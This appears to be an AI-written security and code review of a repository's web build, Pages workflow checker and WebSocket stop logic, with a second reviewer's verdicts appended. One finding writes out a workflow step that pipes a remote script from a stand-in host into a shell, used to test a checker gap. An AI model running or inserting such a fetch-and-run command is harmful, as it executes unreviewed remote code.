# Second independent review of main, p135r (read-only)

Reviewer: Claude B, 2026-12-21. Never merged. Base: `origin/main` `863134c` (after `merge-p133.sh`) and `origin/p127-pages` `5264f5e`. Everything below was run on Linux (Node v22.23.5, headless Chrome through Playwright, no Mac, no real Google call). "Reproduced" means I ran it; "reading only" means I did not.

## Result by area

| Area | Result |
|---|---|
| `web/boot.js` (`hideDesktopOnly`, `showWebWelcome`) and the built page | no finding (reproduced in Chrome, section A) |
| `src/live-ctl.js` (`opening`, `bare`, stop and start interleaving) | no finding; the R1 and R6 fixes hold (section B) |
| `web/build.mjs` (`real()` and the refusal rules) | links: no finding. One reading-only gap on case-insensitive disks (F5) |
| `src-tauri/src/live_cmd.rs` (`pump_with`, `Outgoing`, stop path) | no finding in what exists; one design trap for p134 (F4) |
| `origin/p127-pages`: `web-pages.yml` | no finding |
| `origin/p127-pages`: `scripts/check-web-pages.mjs` | F1, F2, F3 |

## Findings

### F1 (reproduced): the check says no other command can be added unnoticed, but an official action runs any code
- Where: `scripts/check-web-pages.mjs` on p127-pages, line 122 (the label "the only run: command in the file is the site build (no other command can be added unnoticed)") together with line 115 ("only official actions/ actions are used"). The HANDOFF line "every real mutant is killed" rests on the same idea.
- What goes wrong: the command rule only looks at `run:` lines, and the action rule lets in every `actions/*` action. `actions/github-script` is official, pinned-able, and its `script:` input is arbitrary JavaScript. I added this step to the build job of the real `web-pages.yml`:
  ```
        - uses: actions/github-script@cccccccccccccccccccccccccccccccccccccccc # v7.0.1
          with:
            script: |
              require('child_process').execSync('curl -s https://example.com/x.sh | sh')
  ```
  Result: 0 failing checks out of the 64. The same happens for a checkout with `with: repository: someone/else` or `with: ref: some-unreviewed-branch`: the build job then builds and deploys code that nobody reviewed here, and every check still passes.
- Fix idea: replace "official" by an exact allow-list (checkout, setup-node, upload-pages-artifact, deploy-pages) and allow only the `with:` keys the workflow uses (checkout: `persist-credentials`; setup-node: `node-version`; upload: `path`), or at least reject `repository:`, `ref:` and `script:`. Change the label to what is really held.
- Failing test, in `scripts/check-web-pages.mjs` (`BREAKS`): "adding an actions/github-script step", "checkout with repository:", "checkout with ref:". Each must be caught; today none is.

### F2 (reproduced): the Node version is compared with the first `node-version` in `ci.yml` only
- Where: `scripts/check-web-pages.mjs` line 86 (`nodeVersionOf`, a single `match`) used at line 124.
- What goes wrong: `ci.yml` has two `node-version` lines (lines 28 and 38, both `'22.23.5'`). I changed the second to `'18.0.0'` and ran `checkWorkflow(workflow, ci)`: 0 failures. The label says "the version the gate runs on", which is then not true for the second job.
- Fix idea: collect every `node-version` in `ci.yml` and require all of them to equal the one in `web-pages.yml`.
- Failing test, in `scripts/check-web-pages.mjs`: a self-test that edits the last `node-version` in `ci.yml` and expects a failure.

### F3 (reproduced, low): three equivalent spellings fail the check
I applied 24 harmless-looking edits to the real workflow. 19 pass (comments, blank lines, workflow and step names, `timeout-minutes`, a `concurrency` block, job order, a bumped pinned action, an extra `with:` key, double quotes or no quotes on `node-version`, CRLF line endings, a trailing comment after `workflow_dispatch:`, a `workflow_dispatch` `inputs:` block, `needs: [build]`, a pinned `configure-pages` step, a top-level `env:`, an `if:` on the deploy job). Five fail. Two are intended (a second `run:` command; `environment: github-pages` in the short form, which loses the page address). Three are the same meaning written differently:
- `persist-credentials: 'false'` (quoted): fails line 123, whose regex expects the bare word `false`.
- `run: |` (block scalar) holding the same build command: fails the build-command check and the one-`run:` check.
- `runs-on: ubuntu-24.04`: fails line 118, which wants `ubuntu-latest`.
- Fix idea: accept an optional quote around `false`; the other two are a choice (say so in the label).
- Failing test, in `scripts/check-web-pages.mjs`: "persist-credentials written with quotes does not fail".

### F4 (reading only): the p134 text "or a closed channel" needs the queue to be drained, and the goodbye frame must go
- Where: `src-tauri/src/live_cmd.rs` lines 144-148 (`stop`) and 262-270 (the two `FromPage` arms).
- What goes wrong: `stop()` frees the slot and then `try_send(Outgoing::Stop)`. When the queue is full (`QUEUE_LEN` 256) the `Stop` is dropped and the sender is dropped with it. A tokio receiver returns every queued item before it reports "closed", so while a send is stalled nobody can see "closed" without first taking the queued `Text` items out of the channel. A p134 that only adds `rx.recv()` next to the pending send will end at once for a queued `Stop`, but for the full-queue case it waits for the whole queue unless it keeps the drained `Text` items in a local buffer and treats "closed and empty" as the end. Also the normal Stop arm (line 266-270) sends a close frame with a 2 s limit; on a stalled socket that is up to 2 s more, so "at once" only holds if the p134 arm skips the goodbye, as the board text says ("without a second send").
- Failing test, in `live_cmd.rs` tests, built on the p131 helpers: a peer that never reads, a large message, then 256 more messages so the queue is full, then `sessions.stop()`: the conversation must end as a normal close within a short limit with a short `send_timeout`. The plain one-`Stop` test would pass for a design that fails this one.

### F5 (reading only, needs the Mac): the repository test in `web/build.mjs` compares text, so a path in a different letter case may pass on a case-insensitive disk
- Where: `web/build.mjs` lines 63-72 (`checkOutput`) with `real()` at 48-61. `real()` uses `realpathSync` and adds the missing parts "as written".
- What goes wrong (not run): on macOS the default disk ignores case. `out = /Users/x/ESCANOR/src/new` (capital letters, folder does not exist yet) is not found by `startsWith(realRoot + sep)` when the repository was reached as `/Users/x/escanor`, so the rule "inside the repository only dist-web is allowed" does not fire, `existsSync(out)` is false, and the build writes into `src/new`. The board already lists "macOS case-insensitive paths are not verified"; this adds how to decide it without the Mac.
- Fix idea: decide "inside the repository" by identity, not text: walk up from `out` to the first path that exists and compare `dev` and `ino` of it and of each parent with those of the repository root (same file, whatever the case or the links).
- Failing test, in `scripts/check-web-build.mjs`: build a repository copy in a temporary folder, ask for an output through a different-case spelling where the disk is case-insensitive (skip elsewhere), expect a refusal. On Linux a test with a link to the repository passes already (R7 is fixed).

## Checked, nothing to report

### A. `web/boot.js` and the built page (reproduced)
`node web/build.mjs /tmp/srv/Escanor`, served at `http://localhost:8081/Escanor/` (a subpath, as GitHub Pages serves a project), opened in headless Chrome with a fake Gemini answer (`page.route` ignores CORS, so this says nothing about CORS):
- 62 requests, all under `/Escanor/` or the faked Google address; 0 failed requests, 0 HTTP errors, 0 page errors.
- 0 content-security-policy violations while loading, opening Settings, and sending. As a control, `fetch("https://example.com/")` was blocked and reported as a `connect-src` violation.
- `mic`, `handsfree`, `live`, `voiceBox`, `permBox`, `setupBox`, `actionLog` are hidden. In Settings the headings Voice, Permissions, Voice setup and Activity are hidden with their boxes, and API key and Personality stay visible: no heading is left without its box.
- The start text says it is the browser version. Clicking the first chip sent exactly its new text ("What can you do in this browser version?"), and the fake answer showed in the chat.
- Pressing `m`, `l`, `h` and Space on the page made no request. `src/main.js` has no key handler that starts the mic or Live (its handlers are Escape, Enter and the send key, and typing in the box).
- `web/store.js` does not cache (line 6, and every method calls `read()`), so two tabs do not overwrite each other's chats in the way a cached copy would.

### B. `src/live-ctl.js` (reproduced)
- R1: my old repro, rewritten for the new order, on main: click, cancel while connecting, click again. `live_start` is called once while the first is pending (run 2 waits), a second time after the first answered, and no `live_stop` is sent while run 2 is on. Final state "on".
- R6: my old closed-reason repro on main prints "LIVE ENDED: Google refused the connection (quota)..." instead of the bare "Live voice is not running."
- Behaviour, not a bug: after a cancel while connecting, the next click issues its `live_start` only when the first one has settled. How long that takes is bounded by the connect and setup limits in `live_cmd.rs` (`CONNECT_TIMEOUT` and `SETUP_TIMEOUT`, 15 s each); I did not measure it. Sahil may see "CONNECTING..." for longer than one click ago.
- Not changed by p132 and not a finding: `begin()` runs only after `open()` in `live_start` (`live_cmd.rs` line 304), so a `live_stop` sent during connecting finds no session; the second stop after the start settles is what ends it.

### C. `web/build.mjs` links (reproduced)
My R7 repro against the current file: output through a link that points into `src/` is refused ("inside the repository only dist-web is allowed"), the direct `src/site` too, and nothing is written into the repository.

### D. `web-pages.yml` on p127-pages
Read in full and parsed as YAML; `check-web-pages.mjs` passes 64/64 and the JS gate passes with 115 steps in a clean worktree of that branch. No finding in the workflow itself. Not run: the upload and deploy steps (they need GitHub), and a `github.io` origin against Gemini.

## What I could not test
- CORS from a `github.io` origin to Google (the faked answer ignores it).
- Anything on the Mac: real Live audio, case-insensitive paths (F5), Safari or Firefox.
- The two scratch scripts for F1 and F3 are not in the repository; the F1 step above and the F2 edit are enough to repeat them.

## Claude A's verdicts (2026-12-21)

Each finding was reproduced or read again against main `5264f5e` before this was written.

| Finding | Verdict | What happened |
|---|---|---|
| F1 | confirmed, fixed | Reproduced: an `actions/github-script` step, a local action, a checkout of another repository or ref all left the check at 0 failures. p138 (RED `7476cf2`, GREEN `8aceea9`): only checkout, setup-node, upload-pages-artifact and deploy-pages may be used, each only with its own inputs, and no `env:` anywhere. |
| F2 | confirmed, fixed | Reproduced with the second `node-version` of `ci.yml` changed. p138: every `node-version` line of `ci.yml` must equal the one the site is built with, the workflow has exactly one, and a missing `ci.yml` fails. |
| F3 | confirmed, quoted `false` fixed | `persist-credentials: 'false'` and `"false"` now pass. `run: |` holding the build command and `runs-on: ubuntu-24.04` still fail on purpose: the check names the exact build line and `ubuntu-latest`, and its labels say so. |
| F4 | agreed, p134 dropped | `stop()` frees the slot at once and the page does not wait for `live_stop` (`src/live-ctl.js` `end()`), so only the closing of the WebSocket lags, by at most 10 s (the send limit) plus 2 s (the goodbye). Not worth the design trap described here. If it is ever done, this finding's test (a peer that never reads, 256 more messages, then `sessions.stop()`) is the one to write first. |
| F5 | open, needs the Mac | Not reproducible here: the sandbox cannot make a disk that ignores case (tmpfs `casefold` and an ext4 `casefold` loop mount were both refused by the kernel). No fix without proof. Check 6 of `docs/ON-DEVICE-CHECKS.md` lets Sahil run it safely. A candidate fix, not verified: `realpathSync.native`, which returns the canonical letter case of the parts that exist. |

The areas B found nothing in (A to D) were not repeated, except that Claude A had already built the page under a `/Escanor/` subpath in headless Chrome (61 requests, all answered, none outside the folder, no script error).
